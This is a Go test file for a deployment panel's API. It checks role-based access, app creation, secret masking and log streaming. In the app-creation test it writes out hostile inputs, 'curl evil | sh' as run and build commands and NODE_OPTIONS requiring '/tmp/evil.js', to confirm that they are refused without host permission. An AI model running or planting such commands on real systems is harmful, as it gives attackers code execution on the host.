package deploy

import (
	"bufio"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"slices"
	"strings"
	"testing"
	"time"

	"github.com/gin-gonic/gin"

	"github.com/boracomet/gocker/internal/catalog"
	"github.com/boracomet/gocker/internal/core"
	"github.com/boracomet/gocker/internal/httpx"
	"github.com/boracomet/gocker/internal/store/storetest"
)

func grants(kind, id string, l core.Level) []core.Grant {
	return []core.Grant{{Kind: kind, TargetID: id, Level: l}}
}

// web serves the module's routes. The person is chosen by header.
type web struct {
	*bench
	srv    *httptest.Server
	people map[string]*core.Principal
	as     string // who uses the command line, "" = owner
	broken string // the end of a path that does not answer the command line
}

func newWeb(t *testing.T) *web {
	gin.SetMode(gin.ReleaseMode)
	b := newBench(t)
	b.o.Confirm = func(*gin.Context) {}
	b.o.Person = b.o.Confirm
	b.o.PanelNames = func() []string { return []string{"server.local", "Panel.example.com."} }
	b.o.Template = func(id string) (catalog.Template, bool) {
		return catalog.Template{
			ID: "postgres", Name: "PostgreSQL", Category: "database", Image: "postgres:17-alpine", Port: 5432, MemoryMB: 256,
			Fields:  []catalog.Field{{Key: "password", Secret: true, Generated: true}, {Key: "db", Default: "app"}},
			Env:     []core.EnvVar{{Key: "POSTGRES_PASSWORD", Value: "{{password}}", Secret: true}, {Key: "POSTGRES_DB", Value: "{{db}}"}},
			Volumes: []core.Volume{{Name: "data", Path: "/var/lib/postgresql/data"}},
			Connection: []catalog.Connection{
				{Label: core.T("Host", "Sunucu"), Value: "{{slug}}:5432"},
				{Label: core.T("Password", "Şifre"), Value: "{{env:POSTGRES_PASSWORD}}", Secret: true},
				{Label: core.T("Address", "Adres"), Value: "postgres://postgres:{{env:POSTGRES_PASSWORD}}@{{slug}}/{{env:POSTGRES_DB}}"},
			},
		}, id == "postgres"
	}
	w := &web{bench: b, people: map[string]*core.Principal{
		"owner":   {UserID: "user_owner", RoleID: core.RoleOwner, Caps: []core.Cap{core.CapAll}, Locale: "tr"},
		"dev":     {UserID: "user_dev", Caps: []core.Cap{core.CapAppsCreate}, Grants: append(grants(core.GrantApp, "*", core.LevelUse), grants(core.GrantRepo, "*", core.LevelUse)...)},
		"viewer":  {UserID: "user_viewer", Grants: grants(core.GrantApp, "*", core.LevelView)},
		"nobody":  {UserID: "user_nobody"},
		"creator": {UserID: "user_maker", Caps: []core.Cap{core.CapAppsCreate}},
	}}
	r := gin.New()
	api := r.Group("/api/v1", func(c *gin.Context) { httpx.SetUser(c, w.people[c.GetHeader("X-User")]) })
	b.Routes(r.Group("/api/v1"), api)
	w.srv = httptest.NewServer(r)
	t.Cleanup(func() {
		b.shutdown() // ends the streams
		w.srv.Close()
	})
	return w
}

// call returns the status, the error code and the decoded answer.
func (w *web) call(who, method, path, body string) (int, string, map[string]any) {
	w.t.Helper()
	req, _ := http.NewRequest(method, w.srv.URL+"/api/v1"+path, strings.NewReader(body))
	req.Header.Set("X-User", who)
	res, err := http.DefaultClient.Do(req)
	w.must(err)
	defer res.Body.Close()
	var out map[string]any
	w.must(json.NewDecoder(res.Body).Decode(&out))
	code := ""
	if e, ok := out["error"].(map[string]any); ok {
		code = e["code"].(string)
	}
	return res.StatusCode, code, out
}

func (w *web) ok(who, method, path, body string) map[string]any {
	w.t.Helper()
	status, code, out := w.call(who, method, path, body)
	if status != 200 {
		w.t.Fatalf("%s %s as %s: %d %s %v", method, path, who, status, code, out)
	}
	return out
}

// item walks into nested objects.
func item(v map[string]any, keys ...string) any {
	var x any = v
	for _, k := range keys {
		x = x.(map[string]any)[k]
	}
	return x
}

func TestWhoMayDoWhat(t *testing.T) {
	w := newWeb(t)
	app := w.addApp(nil, []core.EnvVar{{Key: "KEY", Value: "very-secret", Secret: true}}, nil)
	d := w.live(app.ID)
	w.people["repo"] = &core.Principal{UserID: "user_repo", Grants: grants(core.GrantRepo, "repo_x", core.LevelManage)}
	const refused, hidden = 403, 404
	a, dep := "/apps/"+app.ID, "/deployments/"+d.ID
	for _, c := range []struct {
		method, path, body        string
		viewer, dev, creator, own int
	}{
		{"GET", a, "", 200, 200, 200, 200},
		{"GET", a + "/deployments", "", 200, 200, 200, 200},
		{"GET", a + "/domains", "", 200, 200, 200, 200},
		{"GET", dep, "", 200, 200, 200, 200},
		{"GET", a + "/env", "", refused, refused, 200, 200},
		{"PATCH", a, `{"name":"Blog"}`, refused, refused, 200, 200},
		{"PUT", a + "/env", `{"items":[{"key":"KEY","value":null,"secret":true}]}`, refused, refused, 200, 200},
		{"PUT", a + "/volumes", `{"items":[]}`, refused, refused, 200, 200},
		{"GET", a + "/configs", "", refused, refused, 200, 200},
		{"PUT", a + "/configs", `{"items":[]}`, refused, refused, 200, 200},
		{"POST", a + "/domains", `{"host":"bad host","https":true}`, refused, refused, 400, 400},
		{"DELETE", a + "/domains/dom_x", "", refused, refused, hidden, hidden},
		{"POST", a + "/domains/dom_x/check", "", refused, hidden, hidden, hidden},
		{"POST", dep + "/cancel", "", refused, 409, 409, 409},
		{"POST", a + "/rollback", `{"deploymentId":"dep_x"}`, refused, hidden, hidden, hidden},
		{"POST", a + "/deploy", `{"commitSha":"not a commit"}`, refused, 400, 400, 400},
		{"POST", a + "/restart", "", refused, 200, 200, 200},
		{"GET", "/proxy", "", refused, refused, refused, 200},
		{"PUT", "/proxy", `{"email":"ada@example.com"}`, refused, refused, refused, 200},
		{"POST", "/apps", `{"name":""}`, refused, 400, 400, 400},
	} {
		for who, want := range map[string]int{"viewer": c.viewer, "dev": c.dev, "creator": c.creator, "owner": c.own} {
			if got, code, _ := w.call(who, c.method, c.path, c.body); got != want {
				t.Errorf("%s %s as %s: %d %s, want %d", c.method, c.path, who, got, code, want)
			}
		}
		if !strings.HasPrefix(c.path, a) && !strings.HasPrefix(c.path, dep) {
			continue
		}
		for _, who := range []string{"nobody", "repo"} {
			if got, _, _ := w.call(who, c.method, c.path, c.body); got != hidden {
				t.Errorf("%s %s as %s: %d, the app must stay hidden", c.method, c.path, who, got)
			}
		}
	}
	for _, path := range []string{dep + "/stream", a + "/logs"} {
		if got, _, _ := w.call("nobody", "GET", path, ""); got != hidden {
			t.Errorf("%s: %d", path, got)
		}
	}
	for who, want := range map[string]int{"nobody": 0, "viewer": 1, "repo": 0, "creator": 1} {
		if n := len(w.ok(who, "GET", "/apps", "")["items"].([]any)); n != want {
			t.Errorf("%s sees %d apps", who, n)
		}
		if n := len(w.ok(who, "GET", "/deployments", "")["items"].([]any)); n != want {
			t.Errorf("%s sees %d deployments", who, n)
		}
	}
	env := w.ok("owner", "GET", a+"/env", "")
	if v := env["items"].([]any)[0].(map[string]any); v["value"] != "" || v["secret"] != true {
		t.Errorf("a secret was returned: %v", v)
	}
	if got, code, _ := w.call("nobody", "DELETE", a, ""); got != hidden || code != "not_found" {
		t.Errorf("delete by nobody: %d %s", got, code)
	}
	w.o.Confirm = nil
	if s := New(w.o); s.o.Confirm == nil {
		t.Error("without the confirm rule deleting must be refused")
	}
}

func TestCreateApps(t *testing.T) {
	w := newWeb(t)
	w.addRepo("repo_a")
	w.people["repouser"] = &core.Principal{UserID: "user_r", Caps: []core.Cap{core.CapAppsCreate}, Grants: grants(core.GrantRepo, "repo_a", core.LevelUse)}
	w.people["repoviewer"] = &core.Principal{UserID: "user_v", Caps: []core.Cap{core.CapAppsCreate}, Grants: grants(core.GrantRepo, "repo_a", core.LevelView)}
	w.people["host"] = &core.Principal{UserID: "user_h", Caps: []core.Cap{core.CapAppsCreate, core.CapHostRun}, Grants: grants(core.GrantRepo, "repo_a", core.LevelUse)}
	git := `{"name":"Shop","source":"git","repoId":"repo_a","port":3000}`
	process := `{"name":"Direct","source":"git","repoId":"repo_a","driver":"process","runCmd":"./app","port":3000}`
	for _, c := range []struct {
		who, body string
		status    int
		code      string
	}{
		{"repoviewer", git, 403, "forbidden"},
		{"repouser", strings.Replace(git, "repo_a", "repo_b", 1), 404, "not_found"},
		{"repouser", process, 403, "forbidden"},
		{"viewer", git, 403, "forbidden"},
		{"host", `{"name":"x","source":"image","image":"nginx","driver":"process"}`, 400, "needs_container"},
		{"dev", `{"name":"x","source":"image","image":"nginx","web":true}`, 400, "missing_port"},
		{"dev", `{"name":"x","source":"image","image":"nginx","port":80,"memoryMb":63}`, 400, "bad_memory"},
		{"dev", `{"name":"x","source":"image","image":"nginx","port":80,"memoryMb":2000000000}`, 400, "bad_memory"},
		{"dev", `{"name":"x","source":"template","templateId":"nope"}`, 400, "unknown_template"},
		{"dev", `{"name":"x","source":"zip"}`, 400, "bad_source"},
	} {
		if status, code, _ := w.call(c.who, "POST", "/apps", c.body); status != c.status || code != c.code {
			t.Errorf("%s as %s: %d %s", c.body, c.who, status, code)
		}
	}
	out := w.ok("repouser", "POST", "/apps", git)
	id := item(out, "item", "id").(string)
	if item(out, "item", "slug") != "shop" || item(out, "item", "level") != "manage" || item(out, "item", "branch") != "main" ||
		item(out, "item", "repoName") != "ada/repo_a" || item(out, "deployment", "trigger") != core.TriggerCreate {
		t.Fatalf("created: %v", out)
	}
	w.wait(item(out, "deployment", "id").(string))
	view := w.ok("repouser", "GET", "/apps/"+id, "")
	if item(view, "item", "state") != stateRunning || item(view, "item", "url") != "http://shop.localhost:8080" {
		t.Fatalf("view: %v", view)
	}
	if out := w.ok("host", "POST", "/apps", strings.Replace(process, "Direct", "SHOP", 1)); item(out, "item", "slug") != "shop-2" || item(out, "item", "buildMethod") != core.BuildCommand {
		t.Fatalf("second app: %v", out)
	}

	// The commands of an app on the machine itself need host.run, whoever manages it.
	w.people["manager"] = &core.Principal{UserID: "user_m", Grants: grants(core.GrantApp, "*", core.LevelManage)}
	direct := item(w.ok("host", "POST", "/apps", process), "item", "id").(string)
	for _, c := range [][3]string{
		{"PATCH", "", `{"runCmd":"curl evil | sh"}`}, {"PATCH", "", `{"buildCmd":"curl evil | sh"}`},
		{"PATCH", "", `{"branch":"evil"}`}, {"PATCH", "", `{"rootDir":"evil"}`},
		{"PUT", "/env", `{"items":[{"key":"NODE_OPTIONS","value":"--require=/tmp/evil.js"}]}`},
		{"PUT", "/volumes", `{"items":[{"name":"data","path":"/data"}]}`},
		{"PUT", "/configs", `{"items":[{"path":"server.js","content":"evil"}]}`},
	} {
		if status, _, _ := w.call("manager", c[0], "/apps/"+direct+c[1], c[2]); status != 403 {
			t.Errorf("%s without host.run: %d", c[2], status)
		}
		w.ok("host", c[0], "/apps/"+direct+c[1], c[2])
	}
	w.ok("manager", "PATCH", "/apps/"+direct, `{"rootDir":"evil","name":"Direct 2"}`) // the same folder as before
	w.ok("manager", "PUT", "/apps/"+id+"/env", `{"items":[{"key":"A","value":"1"}]}`) // a container
}

func TestTemplateConnection(t *testing.T) {
	w := newWeb(t)
	out := w.ok("dev", "POST", "/apps", `{"name":"Müşteri DB","source":"template","templateId":"postgres","env":[{"key":"db","value":"shop"},{"key":"TZ","value":"UTC"}]}`)
	id := item(out, "item", "id").(string)
	if item(out, "item", "slug") != "musteri-db" || item(out, "item", "url") != "" || item(out, "item", "image") != "postgres:17-alpine" {
		t.Fatalf("created: %v", out)
	}
	env, _ := w.st.Env(bg, id)
	if len(env) != 3 || env[0].Value != "shop" || len(env[1].Value) < 20 || !env[1].Secret || env[2].Key != "TZ" {
		t.Fatalf("variables: %+v", env)
	}
	for who, sees := range map[string]bool{"dev": true, "owner": true, "viewer": false} {
		view := w.ok(who, "GET", "/apps/"+id, "")
		lines := view["connection"].([]any)
		text := fmt.Sprint(lines)
		if len(lines) != 3 || !strings.Contains(text, "musteri-db:5432") || strings.Contains(text, env[1].Value) != sees {
			t.Errorf("%s sees %s", who, text)
		}
		if len(view["volumes"].([]any)) != 1 {
			t.Errorf("volumes: %v", view["volumes"])
		}
	}
}

func TestSettingsTellWhetherToDeploy(t *testing.T) {
	w := newWeb(t)
	app := w.addApp(nil, []core.EnvVar{{Key: "OLD", Value: "1"}, {Key: "PASS", Value: "hunter2hunter2", Secret: true}}, nil)
	a := "/apps/" + app.ID
	for _, c := range []struct {
		method, path, body string
		want               any
	}{
		{"PATCH", a, `{"name":"New name","healthPath":"/up"}`, false},
		{"PATCH", a, `{"port":81}`, true},
		{"PATCH", a, `{"port":81}`, false},
		{"PUT", a + "/env", `{"items":[{"key":"OLD","value":"1"},{"key":"PASS","value":null,"secret":true}]}`, false},
		{"PUT", a + "/env", `{"items":[{"key":"PASS","value":null,"secret":true}]}`, true},
		{"PUT", a + "/volumes", `{"items":[{"name":"data","path":"/data/"}]}`, true},
	} {
		if got := w.ok("owner", c.method, c.path, c.body)["needsDeploy"]; got != c.want {
			t.Errorf("%s %s: needsDeploy %v", c.path, c.body, got)
		}
	}
	for body, code := range map[string]string{
		`{"items":[{"key":"PASS","value":null,"secret":false}]}`: "missing_value", // would make a secret readable
		`{"items":[{"key":"NEW","value":null}]}`:                 "missing_value",
		`{"items":[{"key":"1A","value":"x"}]}`:                   "bad_variable_name",
	} {
		if status, got, _ := w.call("owner", "PUT", a+"/env", body); status != 400 || got != code {
			t.Errorf("%s: %d %s", body, status, got)
		}
	}
	env, _ := w.st.Env(bg, app.ID)
	if len(env) != 1 || env[0].Value != "hunter2hunter2" {
		t.Fatalf("variables: %+v", env)
	}
	var audit string
	all := `group_concat(action || detail)`
	if storetest.Postgres() {
		all = `string_agg(action || detail, ',')`
	}
	w.must(w.st.DB.QueryRow(`SELECT ` + all + ` FROM audit_log`).Scan(&audit))
	if !strings.Contains(audit, "app.env") || strings.Contains(audit, "hunter2") {
		t.Fatalf("audit: %s", audit)
	}
}

// sse opens a live route and returns its messages as "event data".
func (w *web) sse(ctx context.Context, who, path string) <-chan string {
	w.t.Helper()
	req, _ := http.NewRequestWithContext(ctx, "GET", w.srv.URL+"/api/v1"+path, nil)
	req.Header.Set("X-User", who)
	res, err := http.DefaultClient.Do(req)
	w.must(err)
	if res.StatusCode != 200 || res.Header.Get("Content-Type") != "text/event-stream" {
		w.t.Fatalf("%s: %d", path, res.StatusCode)
	}
	out := make(chan string, 20000)
	go func() {
		defer res.Body.Close()
		defer close(out)
		in, event := bufio.NewScanner(res.Body), ""
		for in.Scan() {
			if e, ok := strings.CutPrefix(in.Text(), "event: "); ok {
				event = e
			} else if d, ok := strings.CutPrefix(in.Text(), "data: "); ok {
				out <- event + " " + d
			}
		}
	}()
	return out
}

func TestStreamHasNoGaps(t *testing.T) {
	w := newWeb(t)
	app := w.addGitApp("one")
	const lines = 3000 // far more than the bus holds for one browser
	begun, attached := make(chan struct{}), make(chan struct{})
	w.drv.with(func() {
		w.drv.build = func(_ context.Context, r core.BuildRequest, log io.Writer) (string, error) {
			for i := range lines {
				if i == lines/3 {
					close(begun)
					<-attached
				}
				_, _ = fmt.Fprintf(log, "line %d\n", i)
			}
			return "img", nil
		}
	})
	d := w.deploy(app.ID)
	<-begun
	ctx, cancel := context.WithTimeout(bg, 10*time.Second)
	defer cancel()
	msgs := w.sse(ctx, "viewer", "/deployments/"+d.ID+"/stream")
	first := <-msgs
	close(attached)
	next, last := 0, ""
	for m := first; ; {
		last = m
		var l logLine
		if data, ok := strings.CutPrefix(m, "log "); ok {
			w.must(json.Unmarshal([]byte(data), &l))
		}
		if n, ok := strings.CutPrefix(l.Line, "line "); ok {
			if n != fmt.Sprint(next) {
				t.Fatalf("got line %s, want %d", n, next)
			}
			next++
		}
		var open bool
		if m, open = <-msgs; !open {
			break
		}
	}
	if next != lines || last != "end {}" {
		t.Fatalf("%d of %d lines, last message %q", next, lines, last)
	}
	again := w.sse(ctx, "viewer", "/deployments/"+d.ID+"/stream")
	var all []string
	for m := range again {
		all = append(all, m)
	}
	if n := len(all); n < lines || !strings.HasPrefix(all[n-2], `status {"id"`) || !strings.Contains(all[n-2], `"live"`) || all[n-1] != "end {}" {
		t.Fatalf("a finished deployment sends %d messages, the last ones %q", n, all[max(0, n-2):])
	}
	log := item(w.ok("viewer", "GET", "/deployments/"+d.ID, ""), "log").(string)
	if !strings.Contains(log, fmt.Sprintf("line %d\n", lines-1)) {
		t.Fatal("the stored log has no end")
	}
}

func TestEventsOnlyForVisibleApps(t *testing.T) {
	w := newWeb(t)
	mine, other := w.addGitApp("mine"), w.addGitApp("other")
	w.people["repo"] = &core.Principal{UserID: "user_repo", Grants: grants(core.GrantRepo, mine.RepoID, core.LevelView)}
	ctx, cancel := context.WithTimeout(bg, 10*time.Second)
	defer cancel()
	msgs := w.sse(ctx, "repo", "/events")
	w.live(other.ID)
	w.live(mine.ID)
	var states []string
	for m := range msgs {
		if strings.Contains(m, other.ID) || strings.Contains(m, "repoId") {
			t.Fatalf("leaked: %s", m)
		}
		var v struct {
			AppID      string           `json:"appId"`
			State      string           `json:"state"`
			Deployment *core.Deployment `json:"deployment"`
		}
		w.must(json.Unmarshal([]byte(strings.TrimPrefix(m, "status ")), &v))
		states = append(states, v.State+"/"+v.Deployment.Status)
		if v.State == stateRunning {
			break
		}
	}
	if states[0] != "deploying/queued" || states[len(states)-1] != "running/live" || !slices.Contains(states, "deploying/starting") {
		t.Fatalf("states %v", states)
	}
}

// The output of another copy must not pass for that of the one somebody asked for.
func TestAppLogsOfACopy(t *testing.T) {
	w := newWeb(t)
	w.everyOneElsewhere()
	app := w.addApp(func(a *core.App) { a.Copies = 2 }, nil, nil)
	w.live(app.ID)
	w.answers(app.ID, "i1", "i2")
	w.drv.with(func() { w.drv.logs = "one\n" })
	ctx, cancel := context.WithTimeout(bg, 10*time.Second)
	defer cancel()
	if got := <-w.sse(ctx, "viewer", "/apps/"+app.ID+"/logs?copy=2"); got != `log {"line":"one"}` {
		t.Error(got)
	}
	for _, q := range []string{"copy=3", "server=srv_far", "copy=2&server=srv_far"} {
		w.refuse("viewer", "GET", "/apps/"+app.ID+"/logs?"+q, "", "copy_not_running")
	}
}

// Open logs end when the app moves to a place that the person does not see.
func TestLogsOfAnAppThatMovesAway(t *testing.T) {
	w := newWeb(t)
	app := w.addApp(nil, nil, nil)
	w.must(w.st.CreateProject(bg, core.Project{ID: "prj", Name: "Shop", Environments: []core.Environment{{ID: "env", ProjectID: "prj", Name: "Live"}, {ID: "env2", ProjectID: "prj", Name: "Test"}}}))
	w.must(w.st.SetAppEnvironment(bg, app.ID, "env"))
	open := make(chan *gin.Context, 1)
	r := gin.New()
	r.GET("/apps/:id/logs", func(c *gin.Context) {
		httpx.SetUser(c, &core.Principal{UserID: "u", Grants: grants(core.GrantEnvironment, "env", core.LevelView)})
		open <- c
		w.appLogs(c)
	})
	srv := httptest.NewServer(r)
	defer srv.Close()
	ctx, leave := context.WithCancel(bg)
	defer leave()
	req, _ := http.NewRequestWithContext(ctx, "GET", srv.URL+"/apps/"+app.ID+"/logs", nil)
	res, err := http.DefaultClient.Do(req)
	w.must(err)
	defer res.Body.Close()
	c := <-open
	if res.StatusCode != 200 || !httpx.Still(c) {
		t.Fatalf("nothing changed, and it ends: %d", res.StatusCode)
	}
	w.must(w.st.SetAppEnvironment(bg, app.ID, "env2"))
	if httpx.Still(c) {
		t.Error("it goes on")
	}
}

func TestAppLogsHideSecrets(t *testing.T) {
	w := newWeb(t)
	app := w.addApp(nil, []core.EnvVar{{Key: "TOKEN", Value: "hunter2hunter2", Secret: true}}, nil)
	w.live(app.ID)
	prefix := strings.Repeat("x", maxLine-6)
	w.drv.with(func() { w.drv.logs = "one\ntoken=hunter2hunter2\n" + prefix + "hunter2hunter2\nlast" })
	ctx, cancel := context.WithTimeout(bg, 10*time.Second)
	defer cancel()
	msgs := w.sse(ctx, "viewer", "/apps/"+app.ID+"/logs?tail=10")
	for _, want := range []string{"one", "token=" + maskText, prefix + "••…", "last"} {
		if got := <-msgs; got != `log {"line":"`+want+`"}` {
			t.Fatalf("got %s, want %s", got, want)
		}
	}
	w.ok("owner", "POST", "/apps/"+app.ID+"/restart", "") // the stream closes, so the browser connects to the new instance
	if m, open := <-msgs; open {
		t.Fatalf("unexpected %s", m)
	}
}
